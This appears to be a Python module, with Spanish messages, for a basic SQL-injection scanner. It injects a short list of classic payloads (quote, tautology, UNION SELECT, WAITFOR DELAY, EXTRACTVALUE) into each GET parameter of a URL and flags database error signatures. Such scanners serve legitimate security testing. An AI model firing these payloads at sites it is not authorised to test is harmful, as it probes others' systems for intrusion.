import httpx
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

PAYLOADS = [
    ("comilla simple", "'"),
    ("doble comilla", '"'),
    ("comentario SQL", "' --"),
    ("OR tautología", "' OR '1'='1"),
    ("UNION NULL", "' UNION SELECT NULL--"),
    ("sleep básico", "'; WAITFOR DELAY '0:0:3'--"),
    ("error MySQL", "' AND EXTRACTVALUE(1,CONCAT(0x7e,version()))--"),
]

ERROR_SIGNATURES = [
    "sql syntax", "mysql_fetch", "ora-", "pg_query", "sqlite_", "odbc_",
    "microsoft ole db", "unclosed quotation", "sqlexception", "syntax error",
    "warning: mysql", "valid mysql result", "postgresql", "mssql",
    "invalid query", "db error", "database error",
]


async def run(url: str, timeout: int = 15):
    yield "info", f"Probando inyección SQL básica en parámetros de {url}..."
    yield "info", f"Timeout por petición: {timeout}s"

    parsed = urlparse(url)
    params = parse_qs(parsed.query, keep_blank_values=True)

    if not params:
        yield "warn", "No se detectaron parámetros GET en la URL."
        yield "info", "Prueba con una URL que tenga parámetros, ej: https://ejemplo.com/buscar?q=test"
        return

    yield "info", f"Parámetros encontrados: {list(params.keys())}"
    vulnerabilities_found = 0

    async with httpx.AsyncClient(timeout=timeout, follow_redirects=True) as client:
        try:
            baseline = await client.get(url)
            baseline_len = len(baseline.text)
            baseline_status = baseline.status_code
        except Exception as e:
            yield "error", f"No se pudo obtener baseline: {e}"
            return

        for param in params:
            yield "info", f"--- Probando parámetro: {param} ---"
            for payload_name, payload in PAYLOADS:
                test_params = {k: v[0] for k, v in params.items()}
                test_params[param] = payload

                new_query = urlencode(test_params)
                test_url = urlunparse(parsed._replace(query=new_query))

                try:
                    r = await client.get(test_url)
                except Exception:
                    continue

                body_lower = r.text.lower()
                found_error = next((sig for sig in ERROR_SIGNATURES if sig in body_lower), None)

                if found_error:
                    yield "fail", f"Posible SQLi [{payload_name}]: error DB '{found_error}' detectado."
                    vulnerabilities_found += 1
                elif r.status_code == 500:
                    yield "warn", f"[{payload_name}]: respuesta 500 — posible error interno por el payload."
                elif abs(len(r.text) - baseline_len) > 500 and r.status_code != baseline_status:
                    yield "warn", f"[{payload_name}]: respuesta diferente al baseline (status {r.status_code}, diff {len(r.text)-baseline_len} bytes)."

    if vulnerabilities_found == 0:
        yield "pass", "No se detectaron firmas de error SQL obvias (prueba no es exhaustiva)."
    else:
        yield "fail", f"{vulnerabilities_found} posibles vulnerabilidades SQLi detectadas — verificar manualmente."
